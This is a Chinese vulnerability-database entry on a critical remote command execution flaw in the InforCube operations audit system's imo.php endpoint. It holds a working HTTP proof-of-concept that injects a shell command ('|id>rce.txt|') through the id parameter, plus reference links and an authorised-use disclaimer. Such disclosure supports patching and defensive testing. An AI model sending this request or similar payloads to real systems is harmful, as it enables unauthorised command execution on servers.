---
title: InforCube运维管理审计系统 imo.php 远程命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: ''
product: InforCube运维管理审计系统
published: '2025-05-27 14:34:06'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/f3f0148d-983c-4646-a4fe-210b19b87152
biupoc_url: https://poc.biu.life/ti/jO4AeBG0tuSHL3Bk-C2pVCY7MyPPvn6lvRMCnEgrIX63BoXt1uH9PjcbXuo4KvURV2F5aH0FeTWoE6_uhatMb2BQBoa42d-YsbHyTZCb3OPDU4Z9O2KrvDUZuYI0
references:
- https://blog.csdn.net/2301_77442655/article/details/140386905
- https://blog.csdn.net/m0_47398713/article/details/150023646
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.gm7.org/archives/32778
---

# InforCube运维管理审计系统 imo.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jO4AeBG0tuSHL3Bk-C2pVCY7MyPPvn6lvRMCnEgrIX63BoXt1uH9PjcbXuo4KvURV2F5aH0FeTWoE6_uhatMb2BQBoa42d-YsbHyTZCb3OPDU4Z9O2KrvDUZuYI0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：InforCube运维管理审计系统
- **收录日期**：2025-05-27 14:34:06
- **PoC 状态**：Public

## 描述

命令执行漏洞是指攻击者通过构造特定的请求，使得服务器端执行非预期的命令，从而可能导致未授权的数据访问、权限提升、服务中断等严重后果。这种漏洞通常由于应用程序对用户输入的验证不充分或者对外部命令调用缺乏必要的安全控制而产生。

## PoC

```http
GET /api/imo.php?type=immediate&id=|id>rce.txt| HTTP/1.1
Host: 
Accept: application/json, text/plain, */*
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:138.0) Gecko/20100101 Firefox/138.0
```

独立文件：[`pocs/2025/2025_inforcube运维管理审计系统-imo-php-远程命令执行漏洞.http`](../../pocs/2025/2025_inforcube运维管理审计系统-imo-php-远程命令执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/f3f0148d-983c-4646-a4fe-210b19b87152
- https://blog.csdn.net/2301_77442655/article/details/140386905
- https://blog.csdn.net/m0_47398713/article/details/150023646
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.gm7.org/archives/32778
